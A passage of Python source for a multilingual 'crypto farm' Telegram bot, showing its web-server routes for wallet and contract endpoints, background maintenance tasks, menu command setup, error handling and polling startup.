            await asyncio.sleep(420)
            try:
                async with session.get(url) as resp:
                    logger.info("Keep-alive ping OK (%d): %s", resp.status, url)
            except Exception as e:
                logger.warning("Keep-alive ping warning: %s", e)


async def memory_cleanup_task():
    """Periodic memory maintenance to keep RSS footprint minimal on shared hosting."""
    await asyncio.sleep(60)
    while True:
        await asyncio.sleep(900)
        try:
            now = time.monotonic()
            for ip in [k for k, v in _BLOCKED_IPS.items() if now >= v]:
                _BLOCKED_IPS.pop(ip, None)
            for ip in [k for k, ts in _IP_REQUESTS.items() if not ts or (now - ts[-1]) > 120]:
                _IP_REQUESTS.pop(ip, None)
            collected = gc.collect()
            logger.debug("Memory maintenance: collected %d unreachable objects", collected)
        except Exception as e:
            logger.warning("Memory cleanup error: %s", e)


async def start_web_server():
    app = web.Application(
        middlewares=[security_firewall_middleware],
        client_max_size=262144  # 256KB max body for WalletConnect & deployment payloads
    )
    app.router.add_get('/', handle_ping)
    app.router.add_get('/go/pancakeswap', handle_open_pancakeswap)
    app.router.add_get('/go/wc', handle_wc_redirect)
    app.router.add_get('/connect', handle_connect_wallet)
    app.router.add_get('/api/contract', handle_get_contract)
    app.router.add_get('/api/contract/source', handle_get_contract_source)
    app.router.add_get('/api/contract/artifact', handle_get_contract_artifact)
    app.router.add_post('/api/contract/deployed', handle_contract_deployed)
    app.router.add_post('/api/wallet/verify', handle_verify_wallet)
    app.router.add_route('*', '/{tail:.*}', handle_catch_all)

    runner = web.AppRunner(app)
    await runner.setup()
    host = os.environ.get("IP", "0.0.0.0")
    port = int(os.environ.get("PORT", 8080))
    site = web.TCPSite(runner, host, port)
    await site.start()
    logger.info("Web server started on %s:%d (armored with active WAF firewall)", host, port)
    return runner


async def _register_bot_commands(bot: Bot):
    """Register Telegram native menu commands asynchronously after startup."""
    try:
        from aiogram.types import BotCommand
        await bot.set_my_commands([
            BotCommand(command="start", description="🏛 Главное меню / Main Menu / Menu Principale"),
            BotCommand(command="tariffs", description="🪙 Монеты Рима / Roman Coins / Monete di Roma"),
            BotCommand(command="wallet", description="💳 Кошелёк выплат / Payout Wallet / Portafoglio"),
            BotCommand(command="referral", description="🤝 Партнёрская программа / Affiliate (+10%)"),
            BotCommand(command="profile", description="👤 Личный кабинет / Dashboard / Profilo"),
            BotCommand(command="help", description="ℹ️ Справка и FAQ / Help / Guida"),
            BotCommand(command="support", description="💬 Поддержка 24/7 / Support / Supporto"),
        ])
    except Exception as e:
        logger.warning("Could not set bot commands: %s", e)


async def main():
    if not _acquire_instance_lock():
        logger.warning("Another bot instance is already running (lock held). Exiting cleanly.")
        return

    logger.info("=== STARTING CRYPTO FARM TELEGRAM BOT ===")

    # 1. Start web server only in web-hosted environments (Render or Alwaysdata User Program Site)
    web_runner = None
    should_run_web = bool(
        os.environ.get("IP")
        or os.environ.get("RENDER")
        or os.environ.get("RENDER_EXTERNAL_URL")
        or os.environ.get("RUN_WEB_SERVER") == "1"
    )
    if should_run_web:
        try:
            web_runner = await start_web_server()
        except Exception as e:
            logger.warning("Web server notice: could not bind port (%s). Continuing bot polling...", e)

    # 2. Check and log environment variables
    has_token = bool(BOT_TOKEN and len(BOT_TOKEN) > 10)
    has_db = bool(DATABASE_URL and len(DATABASE_URL) > 10)
    logger.info("Config check: BOT_TOKEN present=%s, DATABASE_URL present=%s", has_token, has_db)

    if not has_token or not has_db:
        logger.critical("FATAL: Missing BOT_TOKEN or DATABASE_URL!")
        sys.exit(1)

    # 3. Initialize database with retry, connection pooling & schema indexes
    try:
        await init_db()
        await seed_packages()
        await warm_cache()
        logger.info("Database initialized, indexes verified, packages synced, and cache warmed successfully!")
    except Exception as e:
        logger.critical("Failed to initialize database: %s", e, exc_info=True)
        sys.exit(1)

    # 4. Create bot and dispatcher
    global _BOT_INSTANCE
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=None))
    _BOT_INSTANCE = bot
    dp = Dispatcher(storage=MemoryStorage())

    # 5. Start background maintenance tasks
    if os.environ.get("RENDER_EXTERNAL_URL"):
        asyncio.create_task(keep_alive_task())
    asyncio.create_task(memory_cleanup_task())
    asyncio.create_task(_register_bot_commands(bot))

    # Register routers (admin.router first so administrative FSM states take precedence)
    dp.include_router(admin.router)
    dp.include_router(start.router)
    dp.include_router(packages.router)
    dp.include_router(profile.router)
    dp.include_router(referral.router)
    dp.include_router(support.router)
    dp.include_router(fallback.router)

    # Global error handler: prevent tracebacks from leaking and dismiss spinning buttons
    @dp.error()
    async def global_error_handler(event, exception=None):
        err = exception or getattr(event, "exception", None)
        update = getattr(event, "update", None)
        cb = getattr(update, "callback_query", None) if update else None
        if isinstance(err, TelegramBadRequest) and any(
            m in str(err).lower() for m in ("message is not modified", "query is too old")
        ):
            if cb:
                try:
                    await cb.answer()
                except Exception:
                    pass
            return True

        logger.error("Unhandled bot exception caught safely: %s", err, exc_info=True)
        if cb:
            try:
                await cb.answer("⚠️ Временная ошибка, попробуйте ещё раз", show_alert=False)
            except Exception:
                pass
        return True

    logger.info("Bot polling started! All systems operational.")
    try:
        while True:
            try:
                await dp.start_polling(
                    bot,
                    allowed_updates=dp.resolve_used_update_types(),
                    polling_timeout=25,
                    drop_pending_updates=False
                )
                break
            except (asyncio.CancelledError, KeyboardInterrupt, SystemExit):
                raise
            except Exception as poll_err:
                logger.error("Polling interrupted unexpectedly (%s). Reconnecting in 5s...", poll_err)
                await asyncio.sleep(5)
    finally:
        await bot.session.close()
        if web_runner is not None:
            try:
                await web_runner.cleanup()
            except Exception:
                pass
        if db_module.pool is not None:
            try:
                await db_module.pool.close()
            except Exception:
                pass
        logger.info("Bot stopped gracefully")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        logger.info("Process stopped.")
    except Exception as e:
        logger.critical("Fatal exception in __main__: %s", e, exc_info=True)
        sys.exit(1)
